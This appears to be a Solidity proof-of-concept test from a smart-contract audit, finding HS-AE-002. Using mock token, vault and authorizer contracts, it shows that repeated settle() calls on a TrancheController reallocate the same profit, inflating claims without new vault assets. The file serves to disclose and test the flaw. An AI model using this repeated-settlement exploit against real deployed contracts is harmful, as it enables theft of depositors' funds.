// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.23;

import {TrancheController} from "src/TrancheController.sol";

contract MinimalToken {
    mapping(address => mapping(address => uint256)) public allowance;

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }
}

contract MockAuthorizer {
    function isAuthorized(bytes32, address) external pure returns (bool) {
        return true;
    }
}

contract MockVault {
    mapping(address => uint256) public balanceOf;

    function setAssets(address owner, uint256 assets) external {
        balanceOf[owner] = assets;
    }

    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }
}

contract MockTranche {
    function realize(TrancheController controller) external returns (uint256) {
        return controller.realizeExcess();
    }
}

contract RepeatedSettlementPoC {
    function test_exploit_HS_AE_002_repeatedSettlementReallocatesSameProfit() external {
        MinimalToken asset = new MinimalToken();
        MockVault vault = new MockVault();
        MockAuthorizer authorizer = new MockAuthorizer();
        TrancheController controller = new TrancheController(address(asset), address(vault), address(authorizer));
        MockTranche tranche = new MockTranche();

        controller.registerTranche(address(tranche), 0, 5_000);
        vault.setAssets(address(controller), 100 ether);

        controller.settle();
        assertEq(controller.pendingExcess(address(tranche)), 50 ether, "first settle allocates 50% of profit");
        assertEq(controller.totalClaims(), 50 ether, "unassigned remainder is still outside claims");

        tranche.realize(controller);
        assertEq(controller.pendingExcess(address(tranche)), 0, "report realization clears pending");
        assertEq(controller.totalClaims(), 50 ether, "realization moves pending into baseline only");

        controller.settle();
        assertEq(controller.pendingExcess(address(tranche)), 25 ether, "second settle allocates same remainder again");
        assertEq(controller.totalClaims(), 75 ether, "claims increased without any new vault profit");
        assertEq(controller.vaultAssets(), 100 ether, "vault NAV stayed constant throughout");
    }

    function assertEq(uint256 actual, uint256 expected, string memory message) internal pure {
        require(actual == expected, message);
    }
}
